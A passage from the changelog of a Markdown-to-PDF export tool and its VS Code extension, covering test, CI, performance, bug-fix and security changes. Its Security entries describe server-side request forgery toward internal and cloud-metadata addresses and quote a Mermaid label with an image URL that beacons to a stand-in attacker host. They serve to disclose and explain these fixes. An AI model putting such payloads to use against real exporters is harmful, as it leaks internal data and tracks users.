  Read by the extension alone; the CLI ignores it.
- CI now runs lint + tests on Windows and macOS as well as Linux. The
  platform-specific code (`bootstrap.ts`'s installers, `openCommand`'s PowerShell
  branch, the per-platform icon-cache directory) had never been exercised on the
  platforms it targets.
- A coverage floor in CI (`npm run test:coverage`), set just under the measured
  figures so a real drop fails the build.
- A weekly `Runtime setup` workflow that runs `--setup` and then a real PDF
  export on Windows and macOS. The Windows WeasyPrint installer — the most
  fragile code in the repo — was previously exercised by nothing.
- Dependabot for both npm manifests and the GitHub Actions versions, grouped and
  weekly; plus an `npm audit --omit=dev --audit-level=high` job.
- `npm run check:changelog`, run by the release workflow: a tag can no longer
  ship with everything still sitting under `## [Unreleased]`.
- Dependency updates: sharp 0.34.5 → 0.35.4 (the CVEs above), katex 0.16.47 →
  0.18.6, highlight.js 11.10.0 → 11.12.0, playwright 1.58.2 → 1.63.0, plus
  transitive fixes.

  The markdown-it family moved together, because it could not move apart:
  markdown-it 14.1.1 → 15.0.1, markdown-it-anchor 9.2.0 → 10.0.0,
  markdown-it-attrs 4.3.1 → 5.0.1, markdown-it-deflist 3.0.1 → 4.0.0.
  markdown-it-anchor 10's types are written against markdown-it's own
  declarations rather than `@types/markdown-it`, so taking it without markdown-it
  15 does not compile. markdown-it 15 bundles its own types, so
  `@types/markdown-it` is gone. **The rendered output does not change** — the
  golden HTML export is byte-identical across all four.

  Playwright pins its browser to the package version, so run `--setup` after
  pulling; see the Breaking note above for why no CI job can catch that for you.
- A test suite for `stylesheets.ts` — icon-font detection, the per-platform cache
  directory, and remote-stylesheet inlining against a loopback server. It was the
  module that reaches the network and writes a disk cache, and the least covered.
- **`--watch` follows the document's dependencies.** Each export now reports the
  files it actually read — includes, local images, draw.io sources, the
  stylesheet — and the watch re-points at that set afterwards. Editing a chapter
  re-exports the book that includes it, which is what anyone using `[!include]`
  expected the first time; before, only the file named on the command line
  triggered a run. The set follows the document as it changes: add an include and
  its file is watched from the next run onwards. Files that merely sit beside a
  dependency are not watched — only the ones actually used.
- **The emoji are cached on disk**, in the same per-user cache the icon fonts
  already used (now a shared `cache.ts`). Emoji are the one thing worth caching:
  they are pinned to a Twemoji release, so the bytes behind a URL never change,
  and `wrapEmoji` emits an `<img>` per occurrence — a document with three of them
  fetched three files from a CDN on every export, which with export-on-save meant
  every ⌘S. The same document now exports on a train. Nothing else is cached: a
  document's own remote image is expected to change under us.
- **The VS Code extension has tests.** It shipped ~670 lines with none — including
  two functions whose own comments said they were exported for testing.
  `extension.ts` imports `vscode` at its top, so nothing in it could be loaded by
  a `node --test` process; its editor-free logic now lives in
  `vscode-extension/src/core.ts` and is covered by `src/tests/core.test.ts` (40
  tests): what makes a save trigger an export, the per-document `Export On Save`
  opt-out, the CLI identity check, and the exit-code table. CI compiles, lints
  and now tests the extension.
- Coverage for the Mermaid SVG post-processing — the `<foreignObject>` → `<text>`
  rewrite, the emoji strip and the viewBox sizing that make a browser-rendered
  diagram survive WeasyPrint. It was the least-covered module at 55%, which is a
  bad place for a gap: librsvg renders a broken diagram rather than failing, so a
  regression there ships a PDF with the labels missing and nothing to notice. The
  three functions are pure string work and need no Chromium.
- Test suites for the two least-covered pieces of `index.ts`, which sat at 41%
  line coverage while owning everything that writes to the user's own document.
  `src/tests/watch.test.ts` covers the `--watch` loop — the self-write guard that
  stops an export looping on its own revision stamp, the save-burst debounce, the
  queueing of a change that lands mid-export, and the rule that a failed run does
  not end the watch. `src/tests/main.test.ts` drives whole exports through
  `main()` in-process: output naming, `--output`, the deferred source stamp,
  `--no-bump`, the release bump and `--no-revision-bump`, and the exit codes for
  a missing document, an output that would overwrite the input, and a missing
  output directory. Both run in `--mode html`, so neither needs WeasyPrint,
  Chromium or the network. `index.ts` is at 73%, the tree at 85%; the coverage
  floors moved up with it (lines 79 → 83, functions 77 → 79).

### Changed

- **`npm run check:changelog` now runs in CI as well as at release.** It only ran
  from the release workflow, which is after the tag is pushed — so a missing
  section meant deleting and re-pushing a tag. It now fails the moment
  `version:set` bumps a version whose section nobody has written.
- **`--setup` and `--clear-cache` refuse what they would otherwise ignore.** Both
  are one-shot actions that read no document, and both used to accept anything
  and silently drop half of it: `--setup --clear-cache` ran the setup and never
  touched the cache, and `--clear-cache doc.md` cleared the cache while saying
  nothing about the document it was handed.
- **A save-triggered export reports in the status bar, not a toast.** With
  `exportOnSave` on by default, every ⌘S popped a completion notification, which
  is how a useful feature turns into one people switch off. A manual export still
  shows a cancellable progress notification and a completion toast — you asked
  for that one and are waiting on it. Failures interrupt either way.
- **Cancelling an export now really cancels it.** The CLI is a tree, not a
  process: it runs WeasyPrint through `execFile` and, for a document with Mermaid,
  a headless Chromium through Playwright. The cancel button signalled only the
  CLI, so it reported success while the machine carried on rendering. The child
  is now spawned as its own process group and the group is killed (`taskkill /T`
  on Windows) — and the same happens if you close the window mid-export.
- **The README is three files.** At 40 KB it was the spec for installation, usage,
  every frontmatter key, theme authoring, the markdown feature set and the
  revision workflow at once. The two reference chunks — the ones you look things
  up in rather than read — moved to `docs/FRONTMATTER.md` and `docs/THEMES.md`,
  leaving an 18 KB README that can be read start to finish.
- `parseArgs` and the `--help`/`--list-*` pre-pass now split argv through the same
  `tokenize`. The main loop re-implemented it — fourteen `--flag=value` branches
  beside the spaced forms, with `VALUE_FLAGS` naming the value-taking options a
  third time — so three lists had to agree by hand, and `tokenize` exists because
  they once did not (`--output -h doc.md` printed the help text instead of naming
  an output file). One behaviour change falls out: a value on a boolean flag
  (`--quiet=true`) is now a usage error naming the flag, rather than an "unknown
  option --quiet=true".
- Rendered Mermaid diagrams are substituted back into the document in a single
  pass, like images and draw.io already were. It was one full-document `.replace`
  per diagram, each re-walking the megabytes of SVG data URIs the previous ones
  had inserted.
- Warnings now go to **stderr**; progress and the result line stay on stdout, so
  `export -q > log.txt` no longer swallows exactly the lines worth seeing.
- Playwright is loaded only when a document actually contains a Mermaid diagram,
  cutting roughly 120 ms from every other export.
- The icon-font CSS cache moved from the shared `/tmp` to a per-user cache
  directory, created `0700`.
- Source-document edits (revision date, TOC link cleanup) are now written only
  after an export succeeds. A failed export, or a dry run with no `Mode`, leaves
  the document untouched.
- The VS Code extension debounces save-triggered exports instead of skipping a
  save that arrives while an export is still running.
- `bundle.js` ships only the one Mermaid file the CLI reads (2.8 MB instead of
  68 MB) and skips symlinked themes, which are not part of the package.
- `check-versions.js` now checks lockfile versions too.
- The Markdown → HTML conversion is deferred until after the export mode is
  known. A document with no `Mode` now exits without rendering anything — which
  matters because the VS Code extension exports on save, so this ran for every
  `.md` in the workspace. A 930-line document with no `Mode` now finishes in
  ~0.1 s.
- The VS Code extension only exports on save for documents that declare a `Mode:`
  frontmatter key (or when a mode is forced in settings). Saving a README or a
  scratch note no longer spawns an export process at all.
- `Cover Logo`'s `Background` now accepts a palette name, like every other colour
  key, and every colour key is validated before the export starts instead of from
  inside the cover build — a typo exits 2 in a second, naming the offending key,
  rather than after the markdown render, Mermaid and image inlining.
- Remote stylesheet and font inlining are bounded by `EXPORT_PDF_CONCURRENCY`
  like every other renderer that fans out over document matches.
- In `--mode pdf,html` the source document is stamped as soon as the first output
  lands, so a later WeasyPrint failure can no longer leave an exported file and
  its own source disagreeing about the revision date.
- The source document is read once per export instead of three times: `main()`
  hands the content and parsed frontmatter it already has to
  `convertMarkdownToHtml` rather than having it re-read and re-parse them. The
  render now also sees exactly the bytes that will be written to disk.
- `ExportPlan` no longer carries a `themeName` nobody read — the theme is
  resolved and loaded before the plan runs, so a copy on the plan was a second
  source of truth.


- **CI compiles and lints the VS Code extension.** Nothing outside `release.yml`
  ever built it, so a TypeScript error in `extension.ts` reached `main` and was
  found while cutting a release. Its `lint` script had never run at all: eslint
  was missing from its devDependencies and the script still passed `--ext ts`,
  removed in eslint 9's flat config. It now has a config mirroring the root's,
  and both workflows run it. (First run: clean.)
- **`EXPORT_PDF_MAX_RESPONSE_MB`** makes the per-fetch size ceiling configurable
  like the other limits, instead of a constant in `fetch.ts`.
- **`renderDrawioDiagrams` rewrites the document in one pass**, matching
  `inlineImages`.
- **Every production dependency is pinned exactly.** Nine were on caret ranges
  while the rest were exact — a convention applied to some additions and not
  others. `katex` is the one that matters: its stylesheet is rewritten with
  hand-written regexes, so a release that reformats its `@font-face` rules would
  silently embed fewer fonts and leave WeasyPrint with `url(fonts/…)` references
  it cannot resolve from the user's directory. A new test asserts every font URL
  in the emitted CSS is a `data:` URI, which is what would catch that bump.
- **`npm test` no longer depends on the shell expanding a glob.** The scripts ran
  `node --test dist/tests/*.test.js`; `cmd.exe` does not expand globs, so on
  Windows this worked only on Node 22+, where Node expands it itself — while
  `engines` declares Node ≥ 20.9. Handing `--test` a directory instead is *also*
  not portable (fine on Node 20 and 26, MODULE_NOT_FOUND on 22, which treats the
  path as a file to run), so `scripts/run-tests.js` builds an explicit file list
  — the one spelling every supported version accepts. It carries the coverage
  flags too, keeping `--test-coverage-exclude='dist/tests/**'` out of shell
  quoting on Windows.
- **Source writes are `fsync`ed before the rename.** `rename(2)` is atomic
  against other readers but not against a crash: a filesystem may persist the
  directory entry before the file's contents, leaving the destination pointing at
  a zero-length file — the exact outcome `writeFileAtomic` exists to prevent, on
  the principal's own markdown.
- **`inlineImages` rewrites the document in one pass.** It ran a full-document
  `replaceAll` per matched tag — 140 scans for a document with 40 emoji and 100
  images, most finding nothing because `wrapEmoji` emits duplicate tags. Worth
  about 50 ms on a 1.3 MB document with 400 images, so this is tidiness more than
  speed; the real gain is that a single pass cannot re-match a replacement it
  just inserted.
- **The VS Code extension builds with the same TypeScript major as the CLI.** The
  root is deliberately held at TypeScript 6 — `@typescript-eslint/eslint-plugin`
  peers `typescript >=4.8.4 <6.1.0` — but the hold was only ever applied to one
  of the two manifests, so the extension had drifted to `^7.0.2` and one codebase
  was being built by two compiler majors. Nothing noticed, because the extension
  is compiled by a different script in a different directory; `check:versions`
  now compares the two and fails on a major mismatch.
- **KaTeX's stylesheet is only inlined when the document actually renders math.**
  It was emitted unconditionally: 25KB of CSS plus twenty base64 woff2 faces,
  ~370KB, which on a five-line document with no math was about 90% of the export
  and referenced by nothing. Gating it on the rendered markup (`class="katex…"`,
  which every katex render path emits and nothing else does) takes a math-free
  export from 398KB to 38KB. Documents with math are byte-for-byte unchanged.
- **The `.vsix` is now built per platform, and carries only what can run.** Three
  changes compounding, 80.5MB → 35.3MB for the end user:
  - Pruning `mermaid` to the one browser bundle the CLI reads orphaned its whole
    dependency tree, but `npm ci` had already installed it and nothing removed
    it. A new pass deletes packages unreachable from the CLI's production
    dependencies — 110 packages, 42MB of `@mermaid-js/parser`, `cytoscape`,
    `cytoscape-fcose`, `es-toolkit` and friends that nothing could `require()`.
  - `bundle.js --target <os>-<cpu>` stages and keeps a single platform's `sharp`
    binary instead of all five (~18MB each), and `release.yml` builds one `.vsix`
    per target. VS Code resolves the matching one itself. `npm run package` with
    no target still produces the universal bundle for local use.
  - The bundler now smoke-tests itself: it exports `test-fixtures/pipeline` with
    the bundled CLI, and resolves every `KEEP_ONLY` file from the bundled layout,
    before packaging. A prune that removes too much fails the build instead of
    surfacing as `MODULE_NOT_FOUND` after someone installs the extension. It runs
    before the platform narrowing so the build host's own binary is still there.

### Fixed

- **`--strict` no longer passes a document whose diagrams failed to render.** A
  Mermaid diagram that fails leaves a red error box in the exported PDF, and a
  `.drawio` file that cannot be exported leaves the diagram out of the document
  altogether — both are exactly the broken reference `--strict` exists to refuse,
  and both exited 0. `logger.ts` counts a warning only when the message starts
  with `WARNING:` at column zero, and four call sites did not: Mermaid logged
  `  diagram 3: ERROR — …`, draw.io's missing-file check carried two leading
  spaces on an otherwise correct `WARNING:`, and the two "export produced
  nothing" paths said nothing at all. So the run wrote the broken artifact,
  printed nothing under `--quiet` (which suppresses everything except warnings),
  sent what it did print to stdout instead of stderr, and exited 0 — while a
  missing *image* failed the identical run with exit 6.

  This mattered most where the flag is load-bearing: `--dry-run --strict` is the
  documented pre-commit and CI gate, and the VS Code extension exposes `--strict`
  as a setting, so a pipeline built on it shipped documents with diagrams missing
  and a green exit code.

  All four now raise counted warnings. The draw.io one is raised where the tag is
  actually discarded rather than where the export failed, so it covers all three
  ways an export can return nothing — including draw.io exiting cleanly having
  written no file, which previously warned nowhere at all. Regression tests cover
  each path (they fail against the previous behaviour), and one asserts the
  invariant across `src/`: no `WARNING:` may be preceded by whitespace, which is
  the shape the draw.io bug took while reading, in the source, exactly like the
  thirty-nine that worked.

- **Exported documents carry their own title and author.** Nothing emitted a
  `<title>` or a `<meta name="author">`, so every PDF had a blank `/Title` and
  `/Author` — the fields a reader shows in Document Properties, a document
  management system indexes on, and PDF/UA requires — while the frontmatter had
  both the whole time. The standalone HTML export gets the same `<title>`, so a
  browser tab stops showing the filename. An `.html` input that declares its own
  keeps them. `verify-pdf-export.js` now asserts the title on every theme.
- **The sample documents described a theme this repository does not ship.** All
  twelve `themes/*/sample *.md` files, and `docs/FRONTMATTER.md`, listed a theme
  that is not in the checkout — it is symlinked in from elsewhere and gitignored
  — and used its logo names as the worked examples for `Logo:`,
  `Cover Footer Logo:` and `Footer Logo:`. Anyone cloning the repository and
  following a sample got a hard failure — exit 3,
  `Unknown logo "…" — not a named logo of theme "Default" ((none defined))`.

  The same list omitted `modern`, which the repository does ship. The samples now
  name the twelve themes actually present and use `modern`'s own marks. A test
  walks every shipped theme and fails the build if a sample's list drifts from
  the themes on disk again — built from real directories rather than
  `listThemes()`, which deliberately follows symlinks, so it holds in CI where an
  externally linked theme does not exist.

- **Icon fonts were missed on hand-written markup.** `detectIconFonts` read only
  double-quoted `class` attributes, so `<i class='ph ph-database'>` or
  `<i class=fa-solid>` — both legal, since `html: true` is on — were invisible to
  it. The font was never fetched and the glyph rendered as an empty space, with
  nothing in the log.
- **A remote stylesheet `<link>` is recognised whatever the attribute order.**
  The pattern required `rel` before `href`, an order the HTML spec does not have,
  so `<link href="…" rel="stylesheet">` matched nothing and was left for
  WeasyPrint to fetch at render time. `rel` is also a token list now, so
  `rel="preload stylesheet"` matches — and `alternate stylesheet` is skipped
  deliberately rather than by accident.
- **`--watch` sees the cover.** It reported includes, local images, draw.io
  sources and the stylesheet, but the cover read a hero photo, a cover logo and a
  footer mark and told nobody — so editing the image people iterate on most
  changed nothing. The theme's own CSS `@import` chain and cover template are
  tracked too.
- **A document and the same document included agree on their revision.** There
  were two resolvers with different precedence: one put a top-level `Revision`
  ahead of the newest `Revisions` row, the other behind it. A document carrying
  `Revision: 2` alongside a table ending at 5 reported 5 as itself and stamped
  `(Rev. 2)` on its own heading when included elsewhere. One function now.
- **A missing `%LOCALAPPDATA%` no longer produces a relative install path.**
  `path.join(process.env.LOCALAPPDATA ?? '', …)` degrades to
  `Programs/WeasyPrint/…`, resolved against the working directory — which for
  this tool is wherever the document lives. Harmless for a lookup; the Windows
  installer *created* that directory and unpacked WeasyPrint into it.
- **Stripping print-incompatible CSS is linear, not quadratic.** The pattern
  retried its whole alternation at every offset: 3.4 s on 80 KB of brace-free
  input, where every shipped theme takes 3 ms. Latent rather than live, but the
  input is a stylesheet the user points `-s` at, on every save-triggered export.
- **The `modern` theme's fallback brand colour resolves.** Its stylesheet aliased
  `--brand-*` to `--modern-*`, a palette name carried over from the theme it was
  cloned from and never emitted here, so a document using `modern` with no
  `Style:` rendered four rules with no colour at all.
- **Concurrent save-triggered exports no longer overwrite each other's status.**
  There is one status-bar item and VS Code's auto-save fires per document, so the
  first run to finish printed its result over one still going and hid the item
  out from under it. Runs are counted now.
- **A save-triggered export that fails the same way twice stops interrupting.**
  The first failure still opens a dialog — one that silently produced nothing is
  worse — but an exit 3 for an image you have not added yet should not be modal
  on every subsequent save, which is how people turn `exportOnSave` off. Repeats
  go to the status bar and the output channel; a different failure, or a success,
  interrupts again.
- **The abbreviation glossary no longer reads inside fenced code blocks.** It
  scanned the raw markdown while markdown-it-abbr reads the token stream, so the
  two disagreed: a document *documenting* the `*[ABBR]: Full form` syntax grew a
  glossary entry for its own example, for an abbreviation that appears nowhere in
  the prose. New `stripFencedCode` blanks fenced bodies before the scan, honouring
  the same fence-length rule `includeAsCodeBlock` relies on.
- **`[!include]` nesting is capped at 16 levels.** The cycle guard copies its
  `visited` set per branch on purpose, so a diamond expands both legs rather than
  dropping one — which also means fan-out is unbounded: each level can double,
  with no cycle anywhere for the guard to catch. The cap is far past any real
  document and turns a runaway expansion into a warning.
- **A Mermaid diagram containing `</script>` no longer breaks the render.** The
  diagram source was interpolated into an inline `<script>` with
  `JSON.stringify`, which produces a valid *JavaScript* literal — but the HTML
  parser reads the element first and ends it at the first `</script>` in the raw
  text. A node label like `A["close tag: </script>"]`, ordinary in documentation
  about HTML, truncated the script before `mermaid.render` ran, so the page never
  signalled ready or error and the diagram spent 30 s hitting the render timeout
  before falling back to an error block. Values now go through `jsonForScript`,
  which escapes `<` — closing `</script>` and the `<!--<script` double-escape
  case together.
- **A WeasyPrint failure reports one line instead of a 60-line traceback.**
  WeasyPrint is Python, so a failure arrives as a stack of interpreter frames
  with the actual reason on the last line; `execFile` puts the whole thing in
  `error.message`, which was pasted straight into the thrown error. The full
  traceback is still logged as diagnosis, but the error now reads
  `WeasyPrint failed: weasyprint.urls.URLFetchingError: URLError: …`.
- **A failed PDF export no longer deletes the previous good PDF.** WeasyPrint was
  handed the real output path, and the failure branch unlinked it "to clean up a
  half-written file" — but WeasyPrint dies while fetching or laying out, before it
  ever opens the output, so there was no half-written file to clean up and the
  unlink destroyed the *last successful export* instead. With the VS Code
  extension exporting on every save, one transient failure (a typo in the
  frontmatter, a momentarily missing image) was enough to lose the PDF. WeasyPrint
  now writes to a sibling temp file that is renamed into place only after it exits
  cleanly, matching the guarantee `writeFileAtomic` already gave the source
  document. A clean exit that produced no file is also treated as a failure rather
  than renaming a missing file over a good one.
- Releases could not actually publish: `npm publish --provenance` mints its
  attestation from GitHub's OIDC token and so needs `id-token: write`, which the
  release workflow never granted. Nothing caught it because the publish step is
  skipped when `NPM_TOKEN` is unset, so every dry run went green over a release
  that would have failed at the last step.
- The standalone HTML export left the `html-export` class off a `<body>` that had
  no `class` attribute — reachable with a hand-written `.html` input — so the
  whole page layout scoped to `body.html-export` silently did not apply.
- `Status: Vrijgegeven` suppressed the watermark (correctly) but was then not
  recognised by the revision-date stamp or the post-release bump, both of which
  hardcoded the English spelling. All three now share `isReleasedStatus`.
- The `fill:` strip that protects `currentColor`, `inherit` and `url(…)` only
  worked when the value followed the colon with no space: written the normal way,
  `fill: currentColor` was stripped anyway. Both inliners now share one pattern.
- `Cover Logo`'s `Background` went into a `style` attribute unvalidated, so a
  value carrying `;` injected further CSS declarations.
- `--dpi` is validated as a whole value: `--dpi 300abc` silently became 300 and
  `--dpi 1e3` became 1, because `parseInt` salvages a numeric prefix. Both now
  exit 2, quoting the value given.
- The flag pre-pass no longer reads a flag's *value* as a flag, so
  `--output -h doc.md` names an output file instead of printing the usage text.
- The PDF page scan matched `stream\n` inside `endstream\n`, spending a wasted
  inflate attempt per stream (15 attempts for 8 streams on a one-page export).
- A test derived "today" from `toISOString()` (UTC) while the code stamps the
  local calendar date, so it failed for the hours each day when the two disagree
  — anywhere east of UTC, after local midnight.
- A document whose text mentioned its stylesheet's filename (`theme.css`, which
  every shipped theme uses) silently exported with **no stylesheet at all**,
  while the log still claimed it had been inlined.
- `--setup` built its install commands as shell strings, so a user path
  containing an apostrophe (`C:\Users\O'Brien\…`) broke the Windows install.
  Every external command now goes through `execFile` with an argument array.
- Repeated images — above all emoji, which become one remote request per
  occurrence — are fetched once per unique source instead of once per use.
- **An `<img>` written by hand is handled whatever its quoting.** `html: true` is
  on, so a document may write `<img src='logo.png'>` or `<img src=logo.png>`;
  only the double-quoted form markdown itself emits was ever matched — by the
  image inliner *and* by the draw.io pass. The other two failed silently: not
  inlined, not rendered, no warning, just a missing image in a PDF that has no
  access to the file it points at. A hand-written `.drawio` reference was the
  worst of it, being invisible to both passes at once.
- **A hand-written `class` on a draw.io image no longer produces two class
  attributes.** The marker class merged into `class="` only, so
  `<img class='figure' src='arch.drawio'>` came out carrying both its own class
  attribute and a second one. `drawioImgTag` now rewrites the whole tag — src and
  class alike, in any spelling, in any attribute order — instead of stitching
  together the halves either side of `src`.
- **An author's name can no longer break the frontmatter on release.** The
  revisions row appended by the bump wrote the author unquoted, so a name
  containing a `:` (a title, a department), or a `,` or `}` inside the inline row
  form, produced YAML that no longer parses — on the export that cut the release.
  The date was already quoted; the author now is too.
- **Two exports of one document no longer overwrite each other's edits.** Nothing
  serialises them, and there are three ordinary ways to get two: `--watch`
  alongside a manual run, the extension exporting on save while a CLI export is
  mid-flight, or simply two windows. Each computed its change from the bytes it
  read at the start, so whichever finished second wrote over the other — with the
  principal's own document underneath. Both writers (the revision-date stamp and
  the release bump) now compare-and-swap: if the file changed since it was read,
  the write is skipped with a warning instead of applied. The release bump is the
  one that mattered — on stale numbers it appended a duplicate revisions row and
  reset a status another process had just set.
- **A body image is no longer capped to A4 portrait on every page size.** The cap
  was two constants derived from A4 at a 2 cm margin, so an A3 document, a
  landscape page, or one with narrow margins had its images resized down to fit a
  page smaller than the one they were going on — printed soft, with nothing in the
  log to say so. The cap now comes from the document's own `Page Size`, `Margins`
  and `Orientation`; A4 portrait at 2 cm still yields exactly the previous
  1004 × 1299 px.
- Emoji images are pinned to Twemoji 17.0.3 instead of `@latest`. Whatever the CDN
  served that minute used to be baked into the PDF, so emoji could change shape —
  or stop resolving — between two exports of the same unchanged document, with no
  release on our side. The icon-font CDNs were already pinned.
- A failed Mermaid diagram's error message is HTML-escaped before it goes into the
  page. A parse error quotes the line it choked on, so a label containing `<`
  closed the error block early and spilled the rest of the report into the
  document as markup. The diagram source beside it was already escaped.
- `--watch` now re-exports with the flags it was started with. Each re-run
  re-parsed `process.argv`, which happened to be the same array — but the loop
  and the export no longer share one, so the arguments are passed explicitly
  rather than rediscovered.
- `sudo` installs on Linux no longer hang forever behind a prompt nobody can
  answer; the command is printed to run manually instead.
- An output path whose directory does not exist now fails immediately with a
  usage error, rather than as an unhandled `ENOENT` after all the rendering work.
- Output names no longer lose a `.html` from the middle (`my.html.notes.md`).
- Asset references carrying a query string (`chart.png?v=2`) resolve instead of 404ing.
- An unterminated at-rule in a stylesheet no longer deletes the rest of the file.

### Security

- **A document can no longer make the exporter fetch a private address.** The
  URLs an export fetches — an `<img src>`, a `<link href>`, a theme font — come
  from the document, and the machine exporting it can reach things the document's
  author cannot: a service on `localhost`, an intranet host, a cloud metadata
  endpoint at `169.254.169.254`. The fetched bytes are then *embedded in the
  output*, so a PDF is a fine way to carry an internal page back out — and with
  the extension exporting on save, opening someone else's repository is enough to
  fire the request. Loopback, link-local, private, carrier-grade-NAT,
  benchmarking, multicast and reserved ranges are now refused, in both IPv4 and
  IPv6 (including IPv4-mapped forms), on the first request and on every redirect
  hop. The check runs as the request's own DNS `lookup`, so the address that is
  judged is the address that is dialled — a name cannot resolve public for the
  check and private for the connection. `EXPORT_PDF_ALLOW_PRIVATE_HOSTS=1` opts
  a document that legitimately pulls assets off your own network back in.
- **A repository can no longer choose which program the VS Code extension runs.**
  `platenMarkdownExport.cliPath`, `nodePath`, `extraArgs` and `env` are now
  `machine`-scoped, so they are settable in User Settings only. They decide which
  executable is spawned, with what arguments, in what environment — and `env`
  reaches `NODE_OPTIONS` — none of which is a choice a cloned repository's
  `.vscode/settings.json` should get to make. The per-project knobs that only
  steer the export (`theme`, `mode`, `stylesheet`, `dpi`, `noBump`, `quiet`,
  `openAfterExport`, `exportOnSave`) stay workspace-settable, which is what
  committing them to a repository is for. **If you had any of those four in
  workspace settings, move them to your User Settings — they no longer apply.**
- **An auto-discovered `dist/index.js` must now prove it is this tool.** The
  extension resolves the CLI by looking for `dist/index.js` in the workspace,
  which is an ordinary path for any JavaScript project and was accepted on the
  strength of its name alone. Opening someone else's repository and saving a
  Markdown file with a `Mode:` key therefore ran *their* `dist/index.js` through
  Node — silently, because a program that ignores our flags and exits 0 is
  indistinguishable from a successful export. Every discovered candidate now has
  to carry a sibling `package.json` naming `platen-markdown-export`. An explicit
  `cliPath` is exempt: it is a path you typed, and it is now user-scoped anyway.
- The extension declares `capabilities.untrustedWorkspaces: false` and
  `virtualWorkspaces: false` rather than leaning on VS Code's defaults. Exporting
  spawns a process against files a repository controls, so the position is now
  stated in the manifest, with a reason the trust prompt can show.
- **A Mermaid diagram can no longer make the renderer fetch a URL.** Mermaid runs
  in headless Chromium, and a diagram label is allowed to contain HTML — so
  `A["<img src='https://attacker/?doc=x'>"]` is an ordinary-looking node that
  Chromium dutifully fetched. Mermaid's sanitiser does not stop this and is not
  meant to: it strips `onerror` and `<script>` (verified at every
  `securityLevel`), but an `<img>` with a remote `src` is a legitimate label.
  Measured before the fix: two requests to the attacker's URL per render. With
  the VS Code extension exporting on save, that is a beacon fired by opening
  someone else's repository and pressing save. The render page is fully
  self-contained — the bundle is inlined and the content arrives via
  `setContent` — so every request it makes is now aborted.
- **Mermaid runs at `securityLevel: 'strict'`** (its default) instead of
  `'loose'`. `'loose'` bought click-handler binding, which is meaningless for a
  static SVG headed into a PDF. Verified free: across eight diagram types the
  rendered output is pixel-identical, the only textual differences being
  class-attribute whitespace and a `text-height` attribute no browser has ever
  implemented. The setting is now covered by a test, because a diagram renders
  identically whether or not it just beaconed — the failure is invisible.
- **GitHub Actions are pinned to commit SHAs.** A tag is mutable, so `@v7` meant
  "whatever that repository decides v7 points at today" — which is exactly the
  path a compromised action account takes into a build. Dependabot updates SHA
  pins and the `# vX.Y.Z` comment beside them, so the pin costs nothing to keep.
- **CI declares least-privilege permissions.** `ci.yml` had no `permissions:`
  block, so every job ran with whatever the repository default is — read/write on
  every scope for an older repository, handed to each third-party action and to
  every `npm ci` install script. It now asks for `contents: read`; `release.yml`
  keeps the wider scopes because it actually publishes.
- **A redirect can no longer change scheme or carry headers across origins.**
  `fetchRemote` followed `Location` wherever it pointed: a `file:` target died
  inside `http.get` with a confusing internal error instead of a refusal, and
  request headers were forwarded to whatever host the redirect named. Nothing
  passes headers today, so this was latent — but the parameter is public API, and
  the first caller to add an `Authorization` would have leaked it.
- **The Windows WeasyPrint installer is pinned and hash-verified.** `--setup`
  downloaded an executable from GitHub's `/releases/latest/download/` alias and
  ran it, with nothing to compare the bytes against — and "latest" meant Windows
  users silently ran a different WeasyPrint version from the one this project
  tests against, changing on WeasyPrint's release schedule rather than ours. It
  now fetches a pinned release and verifies its SHA-256 with `Get-FileHash`
  before extracting; the download and the check are a single PowerShell
  invocation so an unverified archive is never unpacked. A mismatch still falls
  back to `pip` (PyPI being its own verified channel) but says loudly that it was
  a verification failure, not a network one.

## [1.0.0]

First tagged release.

[Unreleased]: https://github.com/Womabre/platen-markdown-export/compare/v1.4.0...HEAD
[1.4.0]: https://github.com/Womabre/platen-markdown-export/releases/tag/v1.4.0
[1.3.2]: https://github.com/Womabre/platen-markdown-export/releases/tag/v1.3.2
[1.3.1]: https://github.com/Womabre/platen-markdown-export/releases/tag/v1.3.1
[1.3.0]: https://github.com/Womabre/platen-markdown-export/releases/tag/v1.3.0
[1.2.0]: https://github.com/Womabre/platen-markdown-export/releases/tag/v1.2.0
[1.1.3]: https://github.com/Womabre/platen-markdown-export/releases/tag/v1.1.3
[1.1.2]: https://github.com/Womabre/platen-markdown-export/releases/tag/v1.1.2
[1.1.1]: https://github.com/Womabre/platen-markdown-export/releases/tag/v1.1.1
[1.1.0]: https://github.com/Womabre/platen-markdown-export/releases/tag/v1.1.0
[1.0.4]: https://github.com/Womabre/platen-markdown-export/releases/tag/v1.0.4
[1.0.0]: https://github.com/Womabre/platen-markdown-export/releases/tag/v1.0.0
